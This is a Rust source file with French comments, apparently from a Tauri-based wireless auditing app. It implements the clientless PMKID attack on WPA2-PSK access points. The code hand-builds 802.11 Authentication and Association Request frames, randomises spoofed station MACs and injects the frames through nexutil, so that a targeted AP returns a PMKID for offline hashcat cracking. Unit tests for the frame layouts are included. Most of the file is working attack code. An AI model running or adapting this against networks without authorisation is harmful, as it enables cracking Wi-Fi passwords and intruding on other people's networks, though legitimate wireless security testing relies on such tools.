//! F1b — PMKID actif/clientless : sollicite l'AP par une requête d'association pour obtenir
//! le PMKID sans attendre qu'un vrai client s'associe.
//!
//! `hcxdumptool` est mort sur ce build (docs/jalon0-validation.md §V3 : option socket
//! manquante au niveau noyau **et** injection standard de toute façon KO). Débloqué par la
//! primitive d'injection native ([`crate::inject`], extraite de `deauth.rs`, prouvée en
//! production) : on construit à la main une trame Authentication (open) puis une
//! Association Request (RSN PSK/CCMP) et on les émet via `nexutil -s408`. Beaucoup d'AP
//! grand public calculent le PMKID (HMAC-SHA1-128 du PMK) **dès la toute première tentative
//! d'association**, pas seulement pour un client déjà mis en cache — c'est l'attaque PMKID
//! « clientless » bien connue (hashcat, 2018). S'il répond, l'EAPOL M1 contenant le PMKID est
//! déjà repéré par le pipeline existant (`capture::start` + `crackexport::to_22000`/F3,
//! `handshake.rs`/F2) : ce module **n'ajoute aucune capture**, il n'émet que la sollicitation.
//!
//! # Pipeline d'usage
//! 1. Démarrer une capture sur le canal de l'AP ([`crate::capture::start`]).
//! 2. Appeler [`solicit`] (ou la commande `pmkid_solicit`) avec le BSSID/SSID visés.
//! 3. Arrêter la capture, extraire via F3 (`crackexport::to_22000`) : `pmkid_count` > 0 si
//!    l'AP a répondu.
use std::time::{Duration, SystemTime, UNIX_EPOCH};

use crate::inject;

/// Trame 802.11 Authentication, système ouvert, séquence 1 (requête).
fn auth_frame(sa: [u8; 6], bssid: [u8; 6]) -> Vec<u8> {
    let mut f = vec![0xB0, 0x00, 0x00, 0x00]; // FC (Authentication, mgmt) + duration
    f.extend_from_slice(&bssid); // Addr1 destination = AP
    f.extend_from_slice(&sa); // Addr2 source = station
    f.extend_from_slice(&bssid); // Addr3 BSSID
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl
    f.extend_from_slice(&0u16.to_le_bytes()); // algorithme : système ouvert
    f.extend_from_slice(&1u16.to_le_bytes()); // numéro de séquence auth : 1 (requête)
    f.extend_from_slice(&0u16.to_le_bytes()); // code de statut (ignoré dans une requête)
    f
}

/// Trame 802.11 Association Request minimale : SSID, débits de base, RSN (WPA2-PSK/CCMP).
fn assoc_request_frame(sa: [u8; 6], bssid: [u8; 6], ssid: &str) -> Vec<u8> {
    let mut f = vec![0x00, 0x00, 0x00, 0x00]; // FC (Association Request, mgmt) + duration
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&sa);
    f.extend_from_slice(&bssid);
    f.extend_from_slice(&[0x00, 0x00]); // seq ctrl
    f.extend_from_slice(&0x0431u16.to_le_bytes()); // capability info : ESS + Privacy + Short Slot
    f.extend_from_slice(&10u16.to_le_bytes()); // listen interval

    let ssid = &ssid.as_bytes()[..ssid.len().min(32)];
    f.push(0x00); // tag SSID
    f.push(ssid.len() as u8);
    f.extend_from_slice(ssid);

    f.push(0x01); // tag Supported Rates
    f.push(8);
    f.extend_from_slice(&[0x82, 0x84, 0x8b, 0x96, 0x0c, 0x12, 0x18, 0x24]); // 1,2,5.5,11(basic)+6,9,12,18 Mbps

    let rsn: [u8; 20] = [
        0x01, 0x00, // version 1
        0x00, 0x0f, 0xac, 0x04, // group cipher : CCMP
        0x01, 0x00, 0x00, 0x0f, 0xac, 0x04, // pairwise count=1 : CCMP
        0x01, 0x00, 0x00, 0x0f, 0xac, 0x02, // AKM count=1 : PSK
        0x00, 0x00, // RSN capabilities
    ];
    f.push(48); // tag RSN
    f.push(rsn.len() as u8);
    f.extend_from_slice(&rsn);
    f
}

/// Adresse MAC de station aléatoire, localement administrée (bit 0x02), pour ne pas se faire
/// passer pour un appareil réel. Pas de dépendance `rand` : horloge + PID suffisent ici (pas
/// un besoin cryptographique, juste éviter une collision avec un vrai client).
fn random_station_mac() -> [u8; 6] {
    let nanos = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_nanos()).unwrap_or(0);
    let pid = std::process::id() as u128;
    let seed = nanos ^ (pid << 32);
    let bytes = seed.to_le_bytes();
    [0x02, bytes[1], bytes[2], bytes[3], bytes[4], bytes[5]]
}

/// Émet `rounds` sollicitations (Authentication + Association Request) vers `bssid`/`ssid`.
/// Ne démarre ni n'arrête de capture : l'appelant doit en avoir une active sur le bon canal
/// ([`crate::capture::start`]) pour que l'éventuelle réponse PMKID soit enregistrée.
pub fn solicit(bssid: &str, ssid: &str, rounds: u32) -> Result<u32, String> {
    let bssid_bytes = inject::parse_mac(bssid)?;
    if ssid.is_empty() || ssid.len() > 32 {
        return Err("SSID : 1 à 32 caractères".to_owned());
    }
    let rounds = rounds.clamp(1, 20);
    let mut sent = 0u32;
    for _ in 0..rounds {
        let sa = random_station_mac();
        let auth = [inject::radiotap(0x02), auth_frame(sa, bssid_bytes)].concat();
        inject::send(&auth)?;
        std::thread::sleep(Duration::from_millis(30));
        let assoc = [inject::radiotap(0x02), assoc_request_frame(sa, bssid_bytes, ssid)].concat();
        inject::send(&assoc)?;
        sent += 1;
        std::thread::sleep(Duration::from_millis(120));
    }
    Ok(sent)
}

#[tauri::command]
pub async fn pmkid_solicit(bssid: String, ssid: String, rounds: Option<u32>) -> Result<u32, String> {
    tauri::async_runtime::spawn_blocking(move || solicit(&bssid, &ssid, rounds.unwrap_or(5)))
        .await
        .map_err(|error| error.to_string())?
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn auth_frame_layout() {
        let f = auth_frame([0xaa; 6], [0xbb; 6]);
        assert_eq!(f.len(), 4 + 6 + 6 + 6 + 2 + 2 + 2 + 2);
        assert_eq!(&f[0..4], &[0xB0, 0x00, 0x00, 0x00]);
        assert_eq!(&f[4..10], &[0xbb; 6]); // Addr1 = AP
        assert_eq!(&f[10..16], &[0xaa; 6]); // Addr2 = station
        assert_eq!(u16::from_le_bytes([f[24], f[25]]), 0); // algo = open
        assert_eq!(u16::from_le_bytes([f[26], f[27]]), 1); // seq = 1
    }

    #[test]
    fn assoc_request_contains_ssid_and_rsn() {
        let f = assoc_request_frame([0xaa; 6], [0xbb; 6], "LabAP");
        assert_eq!(&f[0..4], &[0x00, 0x00, 0x00, 0x00]);
        // tag SSID juste après capability info (2) + listen interval (2), à l'offset 24+4=28.
        let ssid_tag_offset = 4 + 6 + 6 + 6 + 2 + 2 + 2;
        assert_eq!(f[ssid_tag_offset], 0x00);
        assert_eq!(f[ssid_tag_offset + 1], 5);
        assert_eq!(&f[ssid_tag_offset + 2..ssid_tag_offset + 7], b"LabAP");
        // tag RSN présent quelque part après, avec AKM PSK (00 0f ac 02).
        assert!(f.windows(4).any(|w| w == [0x00, 0x0f, 0xac, 0x02]));
    }

    #[test]
    fn assoc_request_truncates_oversized_ssid() {
        let f = assoc_request_frame([0; 6], [0; 6], &"A".repeat(40));
        let ssid_tag_offset = 4 + 6 + 6 + 6 + 2 + 2 + 2;
        assert_eq!(f[ssid_tag_offset + 1], 32); // tronqué à 32
    }

    #[test]
    fn solicit_rejects_invalid_bssid_or_ssid() {
        assert!(solicit("not-a-mac", "LabAP", 1).is_err());
        assert!(solicit("aa:bb:cc:dd:ee:ff", "", 1).is_err());
    }

    #[test]
    fn random_station_mac_is_locally_administered() {
        let mac = random_station_mac();
        assert_eq!(mac[0] & 0x02, 0x02);
    }
}
